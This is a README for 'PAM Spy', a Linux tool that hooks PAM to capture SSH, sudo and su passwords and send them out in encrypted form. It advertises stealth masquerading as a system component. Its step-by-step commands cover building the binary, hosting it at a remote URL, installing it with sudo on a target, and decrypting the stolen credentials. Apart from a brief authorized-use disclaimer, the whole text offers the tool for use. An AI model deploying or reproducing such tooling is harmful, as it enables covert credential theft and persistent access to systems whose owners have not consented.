# PAM Spy

A secure and stealthy credential capture tool for Linux systems utilizing the PAM (Pluggable Authentication Modules) framework. This tool captures credentials from various services (SSH, Sudo, Su) and delivers them via encrypted channels.

![Image Placeholder 1](https://i.pinimg.com/736x/da/f2/00/daf2008df8e6365afcda27a6fc5c7ade.jpg)

## Features

- **Hybrid Encryption**: Utilizes RSA-2048 and AES-256-GCM for end-to-end encrypted transcriptions.
- **Stealth Masquerading**: Minimal footprint. The binary masquerades as a legitimate system component.
- **Zero Login Latency**: Employs background forking to ensure zero impact on user login experience.
- **Service Focus**: Targeted monitoring of `sshd`, `sudo`, and `su` services.
- **Interactive Decryptor**: Dedicated helper tool for batch and interactive decryption of captured data.

![Image Placeholder 2](images/1.png)

## Installation

### 1. Key Generation
Generate the necessary RSA key pair on your local management machine:
```bash
go run helper.go -gen
```
Store `private.pem` securely. Use the content of `public.pem` in `main.go`.

### 2. Compilation
Compile the binary for the target system architecture. For most Linux  (Static build):
```bash
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -ldflags "-s -w" -o http_auth main.go
```
Upload the compiled `http_auth` binary to a remote accessible URL.

### 3. Deployment
Execute the installer on the target system with the download URL:
```bash
chmod +x installer.sh
sudo ./installer.sh <DOWNLOAD_URL>
```

![Image Placeholder 3](images/2.png)

## Decryption
![Image Placeholder 3](images/3.png)

Captured logs are sent as Base64 encoded encrypted strings. Use the helper tool to decrypt them.

### Interactive Mode
```bash
go run helper.go
```

### Batch Mode
Save the hashes into a file (one per line) and execute:
```bash
go run helper.go -file list.txt
```

## Uninstallation

To remove all components and restore original PAM configurations:
```bash
sudo ./installer.sh uninstall
```

## Disclaimer
This tool is intended for authorized security auditing and educational purposes only. Unauthorized use on systems without explicit permission is illegal.
